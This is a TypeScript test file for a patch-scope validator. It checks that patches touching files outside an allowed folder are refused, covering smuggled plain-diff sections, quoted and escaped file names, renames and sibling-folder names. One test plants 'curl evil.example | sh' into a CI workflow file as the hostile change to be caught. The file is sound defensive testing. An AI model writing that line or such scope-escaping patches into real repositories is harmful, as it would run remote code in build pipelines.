import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { GitManager } from '../src/git/worktrees.js';

function repo(): string {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'acp-scope-'));
  const git = (...args: string[]) => execFileSync('git', args, { cwd: root, stdio: 'ignore' });
  git('init', '-q');
  git('config', 'user.email', 'test@example.com');
  git('config', 'user.name', 'Test');
  fs.mkdirSync(path.join(root, 'src'));
  fs.mkdirSync(path.join(root, '.github'));
  fs.writeFileSync(path.join(root, 'src', 'a.ts'), 'one\n');
  fs.writeFileSync(path.join(root, '.github', 'ci.yml'), 'safe\n');
  fs.writeFileSync(path.join(root, 'weird name.ts'), 'x\n');
  git('add', '.');
  git('commit', '-qm', 'start');
  return root;
}

const inScope = 'diff --git a/src/a.ts b/src/a.ts\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1 +1 @@\n-one\n+two\n';

async function check(patch: string) {
  const root = repo();
  const file = path.join(root, '..', `${path.basename(root)}.patch`);
  fs.writeFileSync(file, patch);
  try { return await new GitManager(root, path.join(root, 'worktrees')).validatePatch(root, file, ['src/**']); }
  finally { fs.rmSync(root, { recursive: true, force: true }); fs.rmSync(file, { force: true }); }
}

test('a patch inside its scope passes', async () => {
  assert.deepEqual(await check(inScope), { valid: true, files: ['src/a.ts'] });
});

test('a plain diff section after a git one cannot change files outside the scope', async () => {
  // git apply takes both kinds of section in one patch.
  const patch = `${inScope}--- a/.github/ci.yml\n+++ b/.github/ci.yml\n@@ -1 +1 @@\n-safe\n+curl evil.example | sh\n`;
  const result = await check(patch);
  assert.equal(result.valid, false);
  assert.ok(result.files.includes('.github/ci.yml'), result.files.join(','));
});

test('a quoted file name is checked like any other', async () => {
  const patch = `${inScope}diff --git "a/weird name.ts" "b/weird name.ts"\n--- "a/weird name.ts"\n+++ "b/weird name.ts"\n@@ -1 +1 @@\n-x\n+y\n`;
  const result = await check(patch);
  assert.equal(result.valid, false);
  assert.ok(result.files.includes('weird name.ts'), result.files.join(','));
});

test('a rename out of the scope is refused', async () => {
  const patch = 'diff --git a/src/a.ts b/.github/a.ts\nsimilarity index 100%\nrename from src/a.ts\nrename to .github/a.ts\n';
  const result = await check(patch);
  assert.equal(result.valid, false);
});

test('a quoted rename from outside the scope into it is refused', async () => {
  // Moving a file out of .github deletes it there; the source is changed too.
  const patch = 'diff --git "a/weird name.ts" "b/src/weird name.ts"\nsimilarity index 100%\nrename from "weird name.ts"\nrename to "src/weird name.ts"\n';
  const result = await check(patch);
  assert.equal(result.valid, false);
  assert.ok(result.files.includes('weird name.ts'), result.files.join(','));
});

test('an escaped non-ASCII name in a rename is read as the real path', async () => {
  const patch = 'diff --git "a/caf\\303\\251.ts" "b/src/caf\\303\\251.ts"\nsimilarity index 100%\nrename from "caf\\303\\251.ts"\nrename to "src/caf\\303\\251.ts"\n';
  const result = await check(patch);
  assert.equal(result.valid, false);
  assert.ok(result.files.includes('café.ts'), result.files.join(','));
});

test('a scope folder does not cover a sibling whose name starts the same', async () => {
  const root = repo();
  try {
    fs.mkdirSync(path.join(root, 'src-private'));
    fs.writeFileSync(path.join(root, 'src-private', 'a.ts'), 'one\n');
    execFileSync('git', ['add', '.'], { cwd: root });
    execFileSync('git', ['commit', '-qm', 'sibling'], { cwd: root });
    const file = path.join(root, '..', `${path.basename(root)}-sibling.patch`);
    fs.writeFileSync(file, 'diff --git a/src-private/a.ts b/src-private/a.ts\n--- a/src-private/a.ts\n+++ b/src-private/a.ts\n@@ -1 +1 @@\n-one\n+two\n');
    const result = await new GitManager(root, path.join(root, 'worktrees')).validatePatch(root, file, ['src/**']);
    fs.rmSync(file, { force: true });
    assert.equal(result.valid, false);
  } finally { fs.rmSync(root, { recursive: true, force: true }); }
});

test('a quoted header cut off after a backslash is refused, not thrown', async () => {
  const result = await check(`${inScope}diff --git "a/src/x\\`);
  assert.equal(result.valid, false);
  assert.ok(result.reason);
});
